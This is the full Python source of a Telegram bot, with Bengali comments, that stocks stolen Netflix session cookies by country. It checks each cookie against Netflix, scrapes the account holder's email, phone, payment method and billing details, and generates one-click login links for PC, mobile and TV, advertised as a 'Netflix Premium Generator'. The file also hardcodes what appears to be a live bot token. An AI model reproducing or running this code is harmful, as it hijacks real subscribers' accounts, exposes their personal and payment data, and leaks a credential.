import os
import re
import json
import html
import random
import asyncio
import logging
import requests
from telegram import Update, InlineKeyboardButton, InlineKeyboardMarkup
from telegram.constants import ParseMode
from telegram.error import TimedOut, NetworkError
from telegram.ext import (
    Application,
    CommandHandler,
    MessageHandler,
    CallbackQueryHandler,
    filters,
    ContextTypes,
)

logging.basicConfig(
    format="%(asctime)s - %(name)s - %(levelname)s - %(message)s",
    level=logging.INFO
)

# =========================================================
# কনফিগারেশন (এখানে আপনার তথ্য বসান)
# =========================================================
BOT_TOKEN = "9186753243:AAHtQJtfHgS_JJpy9pVxHm_FLXBYmNyjW6c"
ADMIN_ID = 6051207937  # আপনার টেলিগ্রাম User ID দিন (@userinfobot থেকে পাবেন)
DEVELOPER_USERNAME = "@YourUsername"
DB_FILE = "cookies_db.json"

# সাপোর্টেড কান্ট্রি লিস্ট
COUNTRIES = {
    "US": "🇺🇸 USA",
    "FR": "🇫🇷 France",
    "GB": "🇬🇧 UK",
    "DE": "🇩🇪 Germany",
    "CA": "🇨🇦 Canada",
    "IN": "🇮🇳 India",
}


# =========================================================
# ডাটাবেস হ্যান্ডলার
# =========================================================
def load_db() -> dict:
    if not os.path.exists(DB_FILE):
        initial_data = {code: [] for code in COUNTRIES.keys()}
        save_db(initial_data)
        return initial_data
    try:
        with open(DB_FILE, "r", encoding="utf-8") as f:
            data = json.load(f)
            for code in COUNTRIES.keys():
                if code not in data:
                    data[code] = []
            return data
    except Exception:
        return {code: [] for code in COUNTRIES.keys()}


def save_db(data: dict):
    with open(DB_FILE, "w", encoding="utf-8") as f:
        json.dump(data, f, indent=4, ensure_ascii=False)


# =========================================================
# মাল্টিপল কুকি এক্সট্রাক্টর (এক বা একাধিক কুকি ফাইল থেকে বের করার জন্য)
# =========================================================
def extract_all_netflix_ids(raw_text: str) -> list:
    """যেকোনো .txt বা .json ফাইল থেকে এক বা একাধিক NetflixId বের করে"""
    raw_text = raw_text.strip()
    found_ids = []

    # ১. JSON ফরম্যাট চেক (Cookie-Editor এক্সপোর্ট)
    try:
        data = json.loads(raw_text)
        if isinstance(data, list):
            for item in data:
                # যদি সরাসরি কুকি অবজেক্টের লিস্ট হয়
                if isinstance(item, dict) and item.get("name") == "NetflixId" and item.get("value"):
                    found_ids.append(item.get("value"))
                # যদি একাধিক অ্যাকাউন্টের নেস্টেড লিস্ট হয়
                elif isinstance(item, list):
                    for sub_item in item:
                        if isinstance(sub_item, dict) and sub_item.get("name") == "NetflixId" and sub_item.get("value"):
                            found_ids.append(sub_item.get("value"))
    except Exception:
        pass

    # ২. সাধারণ টেক্সট, Netscape বা লাইন-বাই-লাইন ফরম্যাট চেক
    if not found_ids:
        # NetflixId=xxxx প্যাটার্ন খোঁজা
        matches = re.findall(r'NetflixId=([^;\s\n\r]+)', raw_text)
        if matches:
            found_ids.extend(matches)
        else:
            # Netscape ট্যাব-সেপারেটেড ফরম্যাট (NetflixId \t ct%3D...)
            netscape_matches = re.findall(r'NetflixId\s+([^\s\n\r]+)', raw_text)
            if netscape_matches:
                found_ids.extend(netscape_matches)
            else:
                # যদি প্রতি লাইনে শুধু ভ্যালু (ct%3D...) দেওয়া থাকে
                for line in raw_text.splitlines():
                    line = line.strip()
                    if line.startswith("ct%3D") or (len(line) > 50 and " " not in line):
                        found_ids.append(line)

    # ডুপ্লিকেট বাদ দিয়ে ইউনিক লিস্ট রিটার্ন করা
    return list(dict.fromkeys(found_ids))


# =========================================================
# টোকেন জেনারেটর ও কুকি চেকার
# =========================================================
def get_direct_login_token(session: requests.Session, auth_url: str) -> str:
    headers = {
        "Content-Type": "application/json",
        "Accept": "application/json, text/plain, */*",
        "Origin": "https://www.netflix.com",
        "Referer": "https://www.netflix.com/YourAccount"
    }

    try:
        api_url = "https://www.netflix.com/api/shakti/mre/loginToken"
        resp = session.post(api_url, headers=headers, json={"authURL": auth_url}, timeout=12)
        if resp.status_code == 200:
            data = resp.json()
            token = data.get("token") or data.get("loginToken")
            if token:
                return token
    except Exception as e:
        logging.warning(f"Shakti Token API failed: {e}")

    try:
        graphql_url = "https://web.prod.cloud.netflix.com/graphql"
        gql_payload = {
            "operationName": "CreateAutoLoginToken",
            "variables": {"scope": "WEBVIEW_MOBILE_STREAMING"},
            "extensions": {
                "persistedQuery": {
                    "version": 1,
                    "id": "76e97129-f4b5-41a0-a73c-12e674896849"
                }
            }
        }
        gql_resp = session.post(graphql_url, headers=headers, json=gql_payload, timeout=12)
        if gql_resp.status_code == 200:
            gql_data = gql_resp.json()
            token = gql_data.get("data", {}).get("createAutoLoginToken")
            if token:
                return token
    except Exception as e:
        logging.warning(f"GraphQL Token API failed: {e}")

    return None


def check_and_generate_urls(netflix_id: str) -> dict:
    session = requests.Session()
    session.headers.update({
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36",
        "Accept-Language": "en-US,en;q=0.9",
    })
    session.cookies.set("NetflixId", netflix_id, domain=".netflix.com")

    try:
        response = session.get("https://www.netflix.com/YourAccount", timeout=15)
        if "login" in response.url or response.status_code != 200:
            return {"valid": False}

        page_text = response.text

        auth_match = re.search(r'"authURL":"([^"]+)"', page_text)
        auth_url = bytes(auth_match.group(1), "utf-8").decode("unicode_escape") if auth_match else ""

        login_token = get_direct_login_token(session, auth_url)

        if login_token:
            pc_url = f"https://www.netflix.com/?nftoken={login_token}"
            mobile_url = f"https://www.netflix.com/browse?nftoken={login_token}"
            tv_url = f"https://www.netflix.com/tv2?nftoken={login_token}"
        else:
            pc_url = "https://www.netflix.com/login"
            mobile_url = "https://www.netflix.com/login"
            tv_url = "https://www.netflix.com/tv2"

        def extract_field(pattern, default="Unknown"):
            m = re.search(pattern, page_text)
            if not m:
                return default
            try:
                return bytes(m.group(1), "utf-8").decode("unicode_escape")
            except Exception:
                return m.group(1)

        profiles = re.findall(r'"profileName":"([^"]+)"', page_text)
        cleaned_profiles = []
        for p in profiles:
            try:
                cleaned_profiles.append(bytes(p, "utf-8").decode("unicode_escape"))
            except Exception:
                cleaned_profiles.append(p)
        unique_profiles = list(dict.fromkeys(cleaned_profiles))

        ad_plan_match = re.search(r'"isAdSupported":(true|false)', page_text)
        hold_match = re.search(r'"isOnHold":(true|false)', page_text)
        extra_member_match = re.search(r'"hasExtraMembers":(true|false)', page_text)

        return {
            "valid": True,
            "email": extract_field(r'"emailAddress":"([^"]+)"', "Hidden"),
            "phone": extract_field(r'"phoneNumber":"([^"]+)"', "Not Linked"),
            "country": extract_field(r'"countryOfSignup":"([^"]+)"', "Unknown"),
            "plan": extract_field(r'"localizedPlanName":"([^"]+)"', "Premium"),
            "ad_plan": "Yes" if (ad_plan_match and ad_plan_match.group(1) == "true") else "No",
            "quality": extract_field(r'"videoQuality":"([^"]+)"', "UHD"),
            "max_streams": extract_field(r'"maxStreams":(\d+)', "4"),
            "profiles": ", ".join(unique_profiles) if unique_profiles else "Unknown",
            "profile_count": len(unique_profiles) if unique_profiles else 1,
            "status": extract_field(r'"membershipStatus":"([^"]+)"', "CURRENT_MEMBER"),
            "on_hold": "Yes" if (hold_match and hold_match.group(1) == "true") else "No",
            "member_since": extract_field(r'"memberSince":"([^"]+)"', "Unknown"),
            "payment": extract_field(r'"paymentMethodType":"([^"]+)"', "CC"),
            "next_billing": extract_field(r'"nextBillingDate":"([^"]+)"', "Unknown"),
            "extra_members": "Yes" if (extra_member_match and extra_member_match.group(1) == "true") else "No",
            "cookie": f"NetflixId={netflix_id}",
            "pc_url": pc_url,
            "mobile_url": mobile_url,
            "tv_url": tv_url
        }
    except Exception as e:
        logging.error(f"Cookie check error: {e}")
        return {"valid": False}


def format_account_card(info: dict) -> tuple:
    safe_cookie = html.escape(info['cookie'])
    response_text = (
        f"🇳 <b>Netflix Account Generated Successfully!</b>\n\n"
        f"📧 <b>Email :</b> <code>{html.escape(info['email'])}</code> (Yes ⚡)\n"
        f"📞 <b>Phone :</b> <code>{html.escape(info['phone'])}</code> (Yes 🧡)\n"
        f"🌐 <b>Country :</b> <code>{info['country']}</code>\n"
        f"🔖 <b>Plan :</b> <code>{info['plan']}</code> <i>(Ad Plan: {info['ad_plan']} ✅)</i>\n"
        f"📶 <b>Quality :</b> <code>{info['quality']}</code>\n"
        f"👥 <b>Max Streams :</b> <code>{info['max_streams']}</code>\n"
        f"👤 <b>Profiles ({info['profile_count']}) :</b> <code>{html.escape(info['profiles'])}</code>\n"
        f"▶️ <b>Status :</b> <code>{info['status']}</code> <i>(On Hold: {info['on_hold']} ✅)</i>\n"
        f"⭐ <b>Member Since :</b> <code>{info['member_since']}</code>\n"
        f"⚡ <b>Payment :</b> <code>{info['payment']}</code>\n"
        f"💳 <b>Next Billing :</b> <code>{info['next_billing']}</code>\n"
        f"➕ <b>Extra Members :</b> <code>{info['extra_members']}</code>\n\n"
        f"💠 <b>Cookie ✅</b>\n"
        f"<blockquote><code>{safe_cookie}</code></blockquote>\n"
        f"────────────────────\n"
        f"🔗 <b>Developer:</b> {DEVELOPER_USERNAME} 👑\n"
        f"────────────────────"
    )

    keyboard = [
        [
            InlineKeyboardButton("🖥️ PC Login", url=info["pc_url"]),
            InlineKeyboardButton("📱 Mobile Login", url=info["mobile_url"])
        ],
        [
            InlineKeyboardButton("📺 TV Login", url=info["tv_url"])
        ],
        [
            InlineKeyboardButton("🔄 Generate Another", callback_data="menu_generate"),
            InlineKeyboardButton("🏠 Main Menu", callback_data="menu_main")
        ]
    ]
    return response_text, InlineKeyboardMarkup(keyboard)


# =========================================================
# UI মেনু ও বাটন লেআউট
# =========================================================
def get_main_menu_keyboard() -> InlineKeyboardMarkup:
    keyboard = [
        [InlineKeyboardButton("🍿 Netflix Generate", callback_data="menu_generate")],
        [
            InlineKeyboardButton("📊 Stock Status", callback_data="menu_stock"),
            InlineKeyboardButton("🔍 Check Cookie", callback_data="menu_check_help")
        ]
    ]
    return InlineKeyboardMarkup(keyboard)


def get_country_menu_keyboard() -> InlineKeyboardMarkup:
    db = load_db()
    keyboard = []
    row = []
    for code, name in COUNTRIES.items():
        count = len(db.get(code, []))
        btn_text = f"{name} ({count})"
        row.append(InlineKeyboardButton(btn_text, callback_data=f"gen_{code}"))
        if len(row) == 2:
            keyboard.append(row)
            row = []
    if row:
        keyboard.append(row)
    keyboard.append([InlineKeyboardButton("🔙 Back to Main Menu", callback_data="menu_main")])
    return InlineKeyboardMarkup(keyboard)


# =========================================================
# টেলিগ্রাম কমান্ড, ফাইল আপলোড ও মেসেজ হ্যান্ডলার
# =========================================================
async def start_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    welcome_text = (
        "👋 <b>স্বাগতম! Netflix Premium Generator & Checker Bot-এ</b>\n\n"
        "নিচের বাটনগুলো থেকে আপনার পছন্দের অপশনটি বেছে নিন অথবা সরাসরি আপনার <code>NetflixId</code> কুকি ফাইল/টেক্সট পাঠিয়ে চেক করুন।"
    )
    await update.message.reply_text(
        welcome_text,
        parse_mode=ParseMode.HTML,
        reply_markup=get_main_menu_keyboard()
    )


async def add_command_help(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """যদি অ্যাডমিন শুধু /add লিখে সেন্ড করে তবে নিয়ম দেখাবে"""
    if update.effective_user.id != ADMIN_ID:
        await update.message.reply_text("⛔ এই কমান্ডটি শুধুমাত্র বট অ্যাডমিনের জন্য।")
        return

    country_codes = ", ".join(COUNTRIES.keys())
    await update.message.reply_text(
        f"📁 <b>ফাইলের মাধ্যমে কুকি স্টক করার নিয়ম:</b>\n\n"
        f"১. আপনার <code>.txt</code> বা <code>.json</code> কুকি ফাইলটি বটে অ্যাটাচ করুন।\n"
        f"২. ফাইলটি পাঠানোর সময় <b>Caption</b>-এ লিখুন:\n"
        f"<code>/add US</code> (বা অন্য দেশের কোড)\n\n"
        f"<b>সাপোর্টেড কান্ট্রি কোডসমূহ:</b>\n<code>{country_codes}</code>\n\n"
        f"<i>💡 নোট: একটি ফাইলের ভেতরে একাধিক কুকি থাকলেও বট সবগুলো অটোমেটিক অ্যাড করে নেবে!</i>",
        parse_mode=ParseMode.HTML
    )


async def handle_document_input(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """ফাইল (.txt বা .json) রিসিভ করার হ্যান্ডলার (অ্যাডমিন স্টক + কাস্টম চেক)"""
    caption = (update.message.caption or "").strip()
    user_id = update.effective_user.id

    # ফাইলটি ডাউনলোড করে টেক্সট পড়া
    file = await update.message.document.get_file()
    byte_data = await file.download_as_bytearray()
    raw_data = byte_data.decode("utf-8", errors="ignore")

    # ১. যদি অ্যাডমিন ক্যাপশনে /add <COUNTRY_CODE> লিখে ফাইল পাঠান
    if caption.lower().startswith("/add"):
        if user_id != ADMIN_ID:
            await update.message.reply_text("⛔ শুধুমাত্র বট অ্যাডমিন স্টকে ফাইল যুক্ত করতে পারবেন।")
            return

        parts = caption.split()
        if len(parts) < 2:
            await add_command_help(update, context)
            return

        country_code = parts[1].upper()
        if country_code not in COUNTRIES:
            await update.message.reply_text(
                f"❌ ভুল কান্ট্রি কোড! সাপোর্টেড কোড: <code>{', '.join(COUNTRIES.keys())}</code>",
                parse_mode=ParseMode.HTML
            )
            return

        extracted_cookies = extract_all_netflix_ids(raw_data)
        if not extracted_cookies:
            await update.message.reply_text("❌ এই ফাইলের ভেতরে কোনো সঠিক <code>NetflixId</code> খুঁজে পাওয়া যায়নি!", parse_mode=ParseMode.HTML)
            return

        db = load_db()
        added_count = 0
        duplicate_count = 0

        for cid in extracted_cookies:
            if cid not in db[country_code]:
                db[country_code].append(cid)
                added_count += 1
            else:
                duplicate_count += 1

        save_db(db)

        await update.message.reply_text(
            f"✅ <b>ফাইল থেকে কুকি সফলভাবে স্টক করা হয়েছে!</b>\n\n"
            f"🌍 <b>দেশ:</b> {COUNTRIES[country_code]}\n"
            f"📥 <b>নতুন যুক্ত হয়েছে:</b> <b>{added_count}</b> টি\n"
            f"♻️ <b>ডুপ্লিকেট বাদ পড়েছে:</b> <b>{duplicate_count}</b> টি\n"
            f"📦 <b>বর্তমান মোট স্টক:</b> <b>{len(db[country_code])}</b> টি",
            parse_mode=ParseMode.HTML
        )
        return

    # ২. সাধারণ ফাইল আপলোড (কাস্টম কুকি চেক করার জন্য)
    extracted_cookies = extract_all_netflix_ids(raw_data)
    if not extracted_cookies:
        await update.message.reply_text(
            "❌ <b>ভুল ফাইল!</b> ফাইলে কোনো <code>NetflixId</code> পাওয়া যায়নি।\n"
            "<i>(স্টকে অ্যাড করতে চাইলে ফাইল পাঠানোর সময় ক্যাপশনে <code>/add US</code> লিখুন)</i>",
            parse_mode=ParseMode.HTML
        )
        return

    status_msg = await update.message.reply_text("⏳ <i>ফাইল থেকে কুকি চেক ও লগইন লিংক তৈরি হচ্ছে...</i>", parse_mode=ParseMode.HTML)
    info = await asyncio.to_thread(check_and_generate_urls, extracted_cookies[0])

    if not info.get("valid"):
        await status_msg.edit_text("❌ <b>Invalid বা Expired Cookie!</b>", parse_mode=ParseMode.HTML)
        return

    card_text, reply_markup = format_account_card(info)
    await status_msg.edit_text(
        text=card_text,
        parse_mode=ParseMode.HTML,
        reply_markup=reply_markup,
        disable_web_page_preview=True
    )


async def handle_text_input(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """সরাসরি টেক্সট হিসেবে কুকি পাঠালে চেক করবে"""
    raw_data = update.message.text
    extracted_cookies = extract_all_netflix_ids(raw_data)
    
    if not extracted_cookies:
        await update.message.reply_text(
            "❌ <b>ভুল ইনপুট!</b> মেনু ব্যবহার করতে /start লিখুন অথবা সঠিক <code>NetflixId</code> দিন।",
            parse_mode=ParseMode.HTML
        )
        return

    status_msg = await update.message.reply_text("⏳ <i>কুকি চেক ও লগইন লিংক তৈরি হচ্ছে...</i>", parse_mode=ParseMode.HTML)
    info = await asyncio.to_thread(check_and_generate_urls, extracted_cookies[0])

    if not info.get("valid"):
        await status_msg.edit_text("❌ <b>Invalid বা Expired Cookie!</b>", parse_mode=ParseMode.HTML)
        return

    card_text, reply_markup = format_account_card(info)
    await status_msg.edit_text(
        text=card_text,
        parse_mode=ParseMode.HTML,
        reply_markup=reply_markup,
        disable_web_page_preview=True
    )


async def button_callback_handler(update: Update, context: ContextTypes.DEFAULT_TYPE):
    query = update.callback_query
    await query.answer()
    data = query.data

    if data == "menu_main":
        text = (
            "👋 <b>স্বাগতম! Netflix Premium Generator & Checker Bot-এ</b>\n\n"
            "নিচের বাটনগুলো থেকে আপনার পছন্দের অপশনটি বেছে নিন:"
        )
        await query.edit_message_text(text, parse_mode=ParseMode.HTML, reply_markup=get_main_menu_keyboard())

    elif data == "menu_generate":
        text = (
            "🌍 <b>কান্ট্রি সিলেক্ট করুন (Select Country)</b>\n\n"
            "আপনি কোন দেশের Netflix অ্যাকাউন্ট জেনারেট করতে চান? নিচের বাটন থেকে দেশ নির্বাচন করুন:"
        )
        await query.edit_message_text(text, parse_mode=ParseMode.HTML, reply_markup=get_country_menu_keyboard())

    elif data == "menu_stock":
        db = load_db()
        lines = ["📊 <b>বর্তমান Netflix Cookie স্টক তালিকা:</b>\n"]
        total = 0
        for code, name in COUNTRIES.items():
            cnt = len(db.get(code, []))
            total += cnt
            lines.append(f"• {name} : <b>{cnt}</b> টি")
        lines.append(f"\n📦 <b>সর্বমোট স্টক:</b> <b>{total}</b> টি")
        
        keyboard = [[InlineKeyboardButton("🍿 Netflix Generate", callback_data="menu_generate")],
                    [InlineKeyboardButton("🔙 Back to Main Menu", callback_data="menu_main")]]
        await query.edit_message_text("\n".join(lines), parse_mode=ParseMode.HTML, reply_markup=InlineKeyboardMarkup(keyboard))

    elif data == "menu_check_help":
        text = (
            "🔍 <b>কাস্টম কুকি চেকার</b>\n\n"
            "আপনার কাছে থাকা যেকোনো <code>NetflixId</code> কুকি টেক্সট অথবা <code>.txt</code> / <code>.json</code> ফাইল হিসেবে এই চ্যাটে পাঠিয়ে দিন। বটটি সেটি চেক করে ডিরেক্ট লগইন লিংক বানিয়ে দেবে।"
        )
        keyboard = [[InlineKeyboardButton("🔙 Back to Main Menu", callback_data="menu_main")]]
        await query.edit_message_text(text, parse_mode=ParseMode.HTML, reply_markup=InlineKeyboardMarkup(keyboard))

    elif data.startswith("gen_"):
        country_code = data.split("_")[1]
        country_name = COUNTRIES.get(country_code, country_code)
        db = load_db()
        cookies_list = db.get(country_code, [])

        if not cookies_list:
            await query.edit_message_text(
                f"😔 দুঃখিত! বর্তমানে <b>{country_name}</b> এর কোনো কুকি স্টকে নেই।\nঅন্য কোনো দেশ চেষ্টা করুন।",
                parse_mode=ParseMode.HTML,
                reply_markup=get_country_menu_keyboard()
            )
            return

        await query.edit_message_text(
            f"⏳ <i>{country_name} সার্ভার থেকে অ্যাকাউন্ট জেনারেট ও ভেরিফাই করা হচ্ছে...</i>",
            parse_mode=ParseMode.HTML
        )

        valid_info = None
        while cookies_list:
            selected_cookie = random.choice(cookies_list)
            info = await asyncio.to_thread(check_and_generate_urls, selected_cookie)
            if info.get("valid"):
                valid_info = info
                break
            else:
                cookies_list.remove(selected_cookie)
                db[country_code] = cookies_list
                save_db(db)

        if not valid_info:
            await query.edit_message_text(
                f"❌ <b>{country_name}</b> এর সবগুলো কুকি এক্সপায়ার হয়ে গেছে!",
                parse_mode=ParseMode.HTML,
                reply_markup=get_country_menu_keyboard()
            )
            return

        card_text, reply_markup = format_account_card(valid_info)
        await query.edit_message_text(
            text=card_text,
            parse_mode=ParseMode.HTML,
            reply_markup=reply_markup,
            disable_web_page_preview=True
        )


async def error_handler(update: object, context: ContextTypes.DEFAULT_TYPE):
    if isinstance(context.error, (TimedOut, NetworkError)):
        logging.warning("Network/Timeout issue occurred...")
    else:
        logging.error(f"Unexpected error: {context.error}")


def main():
    if BOT_TOKEN == "YOUR_TELEGRAM_BOT_TOKEN_HERE":
        print("❌ Error: কোডের ভেতরে BOT_TOKEN বসান!")
        return

    app = (
        Application.builder()
        .token(BOT_TOKEN)
        .connect_timeout(30.0)
        .read_timeout(30.0)
        .write_timeout(30.0)
        .pool_timeout(30.0)
        .build()
    )

    app.add_handler(CommandHandler("start", start_command))
    app.add_handler(CommandHandler("add", add_command_help))
    app.add_handler(CallbackQueryHandler(button_callback_handler))
    app.add_handler(MessageHandler(filters.Document.ALL, handle_document_input))
    app.add_handler(MessageHandler(filters.TEXT & ~filters.COMMAND, handle_text_input))
    app.add_error_handler(error_handler)

    print("✅ File-Based Stock Netflix Generator Bot is running...")
    app.run_polling(timeout=30, drop_pending_updates=True)


if __name__ == "__main__":
    main()
